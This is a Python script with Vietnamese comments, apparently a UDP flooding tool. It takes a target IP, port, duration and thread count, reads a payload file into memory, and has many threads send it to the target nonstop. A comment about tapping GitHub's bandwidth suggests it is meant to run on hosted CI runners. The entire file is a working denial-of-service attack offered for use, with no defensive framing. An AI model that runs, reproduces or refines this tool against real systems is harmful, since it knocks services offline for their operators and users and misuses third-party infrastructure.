import socket
import threading
import sys
import os
import time

# Cấu hình
PAYLOAD_FILE = "payload.txt"

def attack(target_ip, target_port, duration, data):
    client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    # Tối ưu hóa bộ đệm gửi để tận dụng băng thông GitHub
    client.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 2048 * 1024)
    
    end_time = time.time() + duration
    while time.time() < end_time:
        try:
            client.sendto(data, (target_ip, target_port))
        except:
            pass

def start():
    if len(sys.argv) < 5:
        print("Usage: python main.py [IP] [PORT] [TIME] [THREADS]")
        return

    target_ip = sys.argv[1]
    target_port = int(sys.argv[2])
    duration = int(sys.argv[3])
    threads = int(sys.argv[4])

    if not os.path.exists(PAYLOAD_FILE):
        print(f"❌ Thiếu file {PAYLOAD_FILE}! Hãy tạo nó trước.")
        return

    # Đọc payload vào RAM để đạt tốc độ cao nhất
    with open(PAYLOAD_FILE, "rb") as f:
        data = f.read()

    print(f"🔥 Bắt đầu bắn với Payload {len(data)/1024/1024:.2f} MB...")
    
    for _ in range(threads):
        threading.Thread(target=attack, args=(target_ip, target_port, duration, data), daemon=True).start()

    time.sleep(duration)
    print("✅ Hoàn tất.")

if __name__ == "__main__":
    start()
